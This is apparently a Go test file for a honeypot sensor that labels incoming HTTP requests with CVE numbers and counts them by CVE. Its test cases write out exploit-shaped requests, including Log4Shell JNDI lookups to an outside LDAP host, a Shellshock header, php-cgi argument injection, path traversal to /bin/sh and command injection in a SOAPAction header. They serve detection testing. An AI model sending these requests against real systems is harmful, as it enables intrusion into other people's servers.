package honeypot

import (
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

func TestSensorCVE(t *testing.T) {
	cases := []struct {
		name, method, target, body string
		hdr                        map[string]string
		want                       string
	}{
		{"php2shell", "POST", "/index.php", "--b\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nx\r\n--b--", map[string]string{"Content-Type": "multipart/form-data; boundary=b"}, "CVE-2026-109618"},
		{"php2shell ua", "POST", "/", "a=1", map[string]string{"User-Agent": "php2shell-scan/1.0"}, "CVE-2026-109618"},
		{"weblogic proxy", "GET", "/weblogic//weblogic/..;/bea_wls_internal/ProxyServlet", "", nil, "CVE-2026-21962"},
		{"switchvox", "POST", "/pa", "<request><PhoneIP>1</PhoneIP></request>", nil, "CVE-2026-9586"},
		{"switchvox get", "GET", "/pa?PhoneIP=1", "", nil, ""},
		{"wordpress pear", "GET", "/wp-admin/?x=/usr/local/lib/php/pearcmd.php", "", nil, "CVE-2026-87902"},
		{"thinkphp pear", "GET", "/index.php?lang=../../../../usr/local/lib/php/pearcmd&+config-create+/x", "", nil, "CVE-2022-47945"},
		{"react2shell", "POST", "/", `{"then":"$1:__proto__:then","status":"resolved_model"}`, map[string]string{"Next-Action": "x"}, "CVE-2025-55182"},
		{"nextjs middleware", "GET", "/admin", "", map[string]string{"X-Middleware-Subrequest": "middleware:middleware"}, "CVE-2025-29927"},
		{"sharepoint", "POST", "/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx", "x=1", nil, "CVE-2025-53770"},
		{"sap", "POST", "/developmentserver/metadatauploader?CONTENTTYPE=MODEL&CLIENT=1", "x", nil, "CVE-2025-31324"},
		{"php-cgi", "POST", "/php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "x", nil, "CVE-2024-4577"},
		{"php-cgi old", "POST", "/index.php?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input", "x", nil, "CVE-2012-1823"},
		{"panos", "GET", "/php/utils/x.php/.js.map", "", map[string]string{"X-PAN-AUTHCHECK": "off"}, "CVE-2024-0012"},
		{"log4shell", "GET", "/", "", map[string]string{"X-Api-Version": "${jndi:ldap://203.0.113.5/a}"}, "CVE-2021-44228"},
		{"log4shell path", "GET", "/$%7Bjndi:ldap://203.0.113.5/a%7D", "", nil, "CVE-2021-44228"},
		{"confluence ognl", "GET", "/%24%7B%28%23a%3D1%29%7D/", "", nil, "CVE-2022-26134"},
		{"apache traversal", "GET", "/cgi-bin/.%2e/.%2e/.%2e/bin/sh", "", nil, "CVE-2021-41773"},
		{"proxylogon", "GET", "/ecp/x.js", "", map[string]string{"Cookie": "X-BEResource=a/b~1"}, "CVE-2021-26855"},
		{"gitlab", "POST", "/users/password", "user%5Bemail%5D%5B%5D=a%40b.c&user%5Bemail%5D%5B%5D=x%40y.z", nil, "CVE-2023-7028"},
		{"thinkphp", "GET", "/index.php?s=/Index/think%5Capp/invokefunction&function=call_user_func_array", "", nil, "CVE-2018-20062"},
		{"phpunit", "POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "x", nil, "CVE-2017-9841"},
		{"shellshock", "GET", "/cgi-bin/test.cgi", "", map[string]string{"User-Agent": "() { :; }; echo x"}, "CVE-2014-6271"},
		{"hnap", "POST", "/HNAP1/", "", map[string]string{"SOAPAction": "\"http://purenetworks.com/HNAP1/GetDeviceSettings/`id`\""}, "CVE-2015-2051"},
		{"hnap plain", "GET", "/HNAP1/", "", nil, ""},
		{"fortios", "GET", "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession", "", nil, "CVE-2018-13379"},
		{"tomcat put", "PUT", "/abc.session", "x", nil, "CVE-2025-24813"},
		{"tomcat get", "GET", "/abc.session", "", nil, ""},
		{"plain", "GET", "/", "", nil, ""},
		{"wp login", "POST", "/wp-login.php", "log=admin&pwd=x", nil, ""},
		{"env", "GET", "/.env", "", nil, ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := httptest.NewRequest(c.method, c.target, strings.NewReader(c.body))
			r.Header.Set("User-Agent", "Mozilla/5.0")
			for k, v := range c.hdr {
				r.Header.Set(k, v)
			}
			if got := sensorCVE(r, []byte(c.body)); got != c.want {
				t.Fatalf("%q, erwartet %q", got, c.want)
			}
		})
	}
	// Liste: Nummern und Merkmale sauber (klein geschrieben, nie leer)
	for _, c := range sensorCVERules {
		if !strings.HasPrefix(c.id, "CVE-") || len(c.path)+len(c.has)+len(c.raw) == 0 {
			t.Errorf("Eintrag %+v", c)
		}
		for _, x := range append(append(append([]string{}, c.path...), c.has...), c.raw...) {
			if x == "" || x != strings.ToLower(x) {
				t.Errorf("%s: Merkmal %q", c.id, x)
			}
		}
	}
}

// An der Falle: Etikett im Detail, Art http:exploit; ein Forschungs-Scanner bleibt Forschung.
func TestSensorCVEEvent(t *testing.T) {
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcHTTP, p, ""}}})
	cl := &http.Client{Timeout: 5 * time.Second}
	base := "http://" + sensorAddrOf(p)

	sensorGet(t, cl, "POST", base+"/index.php", "Mozilla/5.0", "--b\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nx\r\n--b--",
		map[string]string{"Content-Type": "multipart/form-data; boundary=b"})
	e := rec.wait(t, func(e Event) bool { return e.Path == "/index.php" })
	if e.Kind != KindHTTPExploit || !strings.Contains(e.Detail, "cve=CVE-2026-109618") {
		t.Fatalf("%+v", e)
	}
	sensorGet(t, cl, "GET", base+"/_layouts/15/ToolPane.aspx", "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", "", nil)
	e = rec.wait(t, func(e Event) bool { return strings.HasPrefix(e.Path, "/_layouts/") })
	if e.Kind != KindScannerResch || !strings.Contains(e.Detail, "cve=CVE-2025-53770") {
		t.Fatalf("%+v", e)
	}
	sensorGet(t, cl, "GET", base+"/.env", "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", "", nil)
	e = rec.wait(t, func(e Event) bool { return e.Path == "/.env" })
	if e.Kind != KindScannerResch || !strings.Contains(e.Detail, "bait=env") {
		t.Fatalf("%+v", e)
	}
}

func TestStoreByCVE(t *testing.T) {
	s := newTestStore(t)
	ctx := context.Background()
	sink := s.Sink()
	now := time.Now()
	for i := 0; i < 3; i++ {
		sink(Event{Time: now, Service: SvcHTTP, Port: 80, Kind: KindHTTPExploit, Src: ip("192.0.2.1"), Detail: "cve=CVE-2026-109618"})
	}
	sink(Event{Time: now, Service: SvcHTTP, Port: 80, Kind: KindHTTPRCE, Src: ip("192.0.2.2"), Detail: "rce,cve=CVE-2018-20062,sni=a.example"})
	sink(Event{Time: now, Service: SvcHTTP, Port: 80, Kind: KindHTTPExploit, Src: ip("192.0.2.3"), Detail: "path:/.env,cve=CVE-2026-109618"})
	sink(Event{Time: now, Service: SvcHTTP, Port: 80, Kind: KindHTTPScan, Src: ip("192.0.2.4"), Detail: "sni=cve=x.example"})
	if err := s.Flush(ctx); err != nil {
		t.Fatal(err)
	}
	st, err := s.Stats(ctx, now.Add(-time.Hour), 0)
	if err != nil {
		t.Fatal(err)
	}
	if len(st.ByCVE) != 2 || st.ByCVE[0].Key != "CVE-2026-109618" || st.ByCVE[0].Count != 4 || st.ByCVE[1].Key != "CVE-2018-20062" || st.ByCVE[1].Count != 1 {
		t.Fatalf("by cve: %+v", st.ByCVE)
	}
}
